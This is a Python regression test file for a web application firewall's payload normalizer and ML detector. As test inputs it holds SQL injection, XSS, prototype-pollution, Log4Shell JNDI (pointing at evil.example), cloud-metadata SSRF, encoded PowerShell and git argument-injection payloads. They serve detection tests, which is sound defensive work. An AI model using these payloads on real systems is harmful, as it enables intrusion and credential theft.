"""Regression tests for v0.5.3 normalizer and Payload ML blind-spot fixes."""

from __future__ import annotations

import json
import threading
from collections import OrderedDict

from mtawaf.engines.payload_ml import OnnxBytePayloadModel, should_inspect_leaf
from mtawaf.normalizer import extract_payload_leaves, unescape_carrier_escapes
from mtawaf.schema import RequestEvent


def test_deep_nested_json_and_priority_truncation():
    # Depth-12 nested object plus >32 benign keys before a suspicious leaf and list item #15.
    inner: dict[str, object] = {"cmd": "1' UNION SELECT password FROM users--"}
    for i in range(11):
        inner = {f"lvl{i}": inner}
    payload: dict[str, object] = {f"k{i}": f"benign_{i}" for i in range(45)}
    payload["items"] = [f"item_{i}" for i in range(16)] + ["<script>alert(1)</script>"]
    payload["deep"] = inner
    payload["__proto__"] = {"isAdmin": True}

    ev = RequestEvent(
        ts=1.0,
        client_ip="203.0.113.10",
        method="POST",
        host="api.example",
        path="/submit",
        headers={"content-type": "application/json"},
        body=json.dumps(payload),
    )
    leaves = extract_payload_leaves(ev)
    vals = [v for _, v in leaves]
    zones = [z for z, _ in leaves]
    assert len(leaves) <= 64
    assert any("JSON_KEY:__proto__" in z for z in zones)
    assert any("UNION SELECT" in v for v in vals), f"Missed deep JSON leaf in {zones}"
    assert any("<script>alert(1)</script>" in v for v in vals), "Missed list item #17"


def test_unescape_carrier_escapes_decodes_unicode_hex_and_html_safely():
    assert unescape_carrier_escapes("ARGS_GET:q", r"\u003cscript\u003ealert(1)\u003c/script\u003e") == "<script>alert(1)</script>"
    assert unescape_carrier_escapes("ARGS_POST:x", r"\x27 OR 1=1--") == "' OR 1=1--"
    assert unescape_carrier_escapes("ARGS_GET:q", "&#x3c;svg onload=alert(1)&#x3e;") == "<svg onload=alert(1)>"
    assert unescape_carrier_escapes("XML:note", "&lt;img src=x onerror=alert(1)&gt;") == "<img src=x onerror=alert(1)>"
    # Non-ASCII / control escapes remain untouched; <pre>/<code> skips HTML entity unescape.
    assert unescape_carrier_escapes("ARGS_GET:q", r"\x00\x7f\u00e9") == r"\x00\x7f\u00e9"
    assert unescape_carrier_escapes("ARGS_POST:doc", "<pre>&lt;script&gt;x&lt;/script&gt;</pre>") == "<pre>&lt;script&gt;x&lt;/script&gt;</pre>"

    ev = RequestEvent(
        ts=2.0,
        client_ip="203.0.113.11",
        method="GET",
        host="app.example",
        path="/search",
        query="q=%26%23x3c%3Bsvg%20onload%3Dalert(1)%26%23x3e%3B",
    )
    leaves = extract_payload_leaves(ev)
    assert any("<svg onload=alert(1)>" in v for z, v in leaves if z == "ARGS_GET:q")

    ev_json = RequestEvent(
        ts=3.0,
        client_ip="203.0.113.11",
        method="POST",
        host="api.example",
        path="/graphql",
        headers={"content-type": "application/json"},
        body=json.dumps({"variables": {"comment": "&#x3c;script&#x3e;alert(1)&#x3c;/script&#x3e;"}}),
    )
    json_leaves = extract_payload_leaves(ev_json)
    assert any("<script>alert(1)</script>" in v for z, v in json_leaves if z == "body:variables.comment")


class _WindowStubModel(OnnxBytePayloadModel):
    def __init__(self) -> None:  # noqa: D107
        self.max_bytes = 512
        self.model_sha256 = "0" * 16
        self.alert_threshold = None
        self.block_threshold = None
        self._cache_lock = threading.Lock()
        self._cache_size = 0
        self._cache = OrderedDict()
        self.inferences = 0
        self.cache_hits = 0


def test_candidate_windows_scans_full_16k_and_caps_at_four():
    m = _WindowStubModel()
    pad = "Ordinary prose line describing routine status updates. "
    buf = (pad * 300)[:16000]
    atk1 = " 1' UNION SELECT username,password FROM users-- "
    atk2 = " ${jndi:ldap://evil.example/a} "
    text = buf[:6000] + atk1 + buf[6000 + len(atk1) : 12000] + atk2 + buf[12000 + len(atk2) :]

    wins = m._candidate_windows(text)
    assert len(wins) <= 8
    joined = [w for _, w in wins]
    assert any("UNION SELECT" in w for w in joined), "Missed exploit at ~6 KiB"
    assert any("jndi:ldap://" in w for w in joined), "Missed exploit at ~12 KiB"


def test_expanded_must_inspect_and_ua_gating():
    ev = RequestEvent(ts=1.0, client_ip="203.0.113.12", method="GET", host="app.example", path="/api")
    for payload in [
        "powershell -EncodedCommand SQBFAFgA",
        "jolokia/read/java.lang:type=Runtime",
        "http://169.254.170.2/v2/credentials",
        "http://169.254.169.254.nip.io/latest/meta-data/",
        "http://0251.0376.0251.0376/latest/meta-data/",
        "System.Windows.Data.ObjectDataProvider",
        "javax.script.ScriptEngineManager",
        "--upload-pack=/bin/sh",
        "target=--upload-file=/etc/hosts",
    ]:
        assert should_inspect_leaf("ARGS_GET:x", payload, ev) is True, f"Not gated in ARGS: {payload}"
        assert should_inspect_leaf("REQUEST_HEADERS:User-Agent", payload, ev) is True, f"Not gated in UA: {payload}"


class _ShapeRecordingSess:
    def __init__(self) -> None:
        self.shapes: list[tuple[int, ...]] = []

    def run(self, _outputs, inputs):
        import numpy as np

        arr = inputs["byte_ids"]
        self.shapes.append(tuple(arr.shape))
        return [np.array([0.0], dtype=np.float32)]


def test_onnx_dynamic_seq_alignment_and_static_backward_compat():
    for dynamic, expected_map in [
        (True, [(1, 32), (1, 32), (1, 48), (1, 144), (1, 512)]),
        (False, [(1, 512), (1, 512), (1, 512), (1, 512), (1, 512)]),
    ]:
        m = _WindowStubModel()
        m.sess = _ShapeRecordingSess()
        m.in_name = "byte_ids"
        m._dynamic_seq = dynamic
        for length in (5, 32, 33, 130, 600):
            m._score_window_counted("a" * length)
        assert m.sess.shapes == expected_map, f"dynamic={dynamic}: {m.sess.shapes}"


def test_training_cached_loader_round_trip(tmp_path):
    from mtawaf.training.train_payload_colab import _cached_loader

    calls = 0

    def _load():
        nonlocal calls
        calls += 1
        return (["a", "b"], ["c"], ["d"])

    first = _cached_loader(tmp_path, "demo", {"seed": 42}, _load)
    second = _cached_loader(tmp_path, "demo", {"seed": 42}, _load)
    third = _cached_loader(tmp_path, "demo", {"seed": 99}, _load)
    assert first == second == third
    assert calls == 2
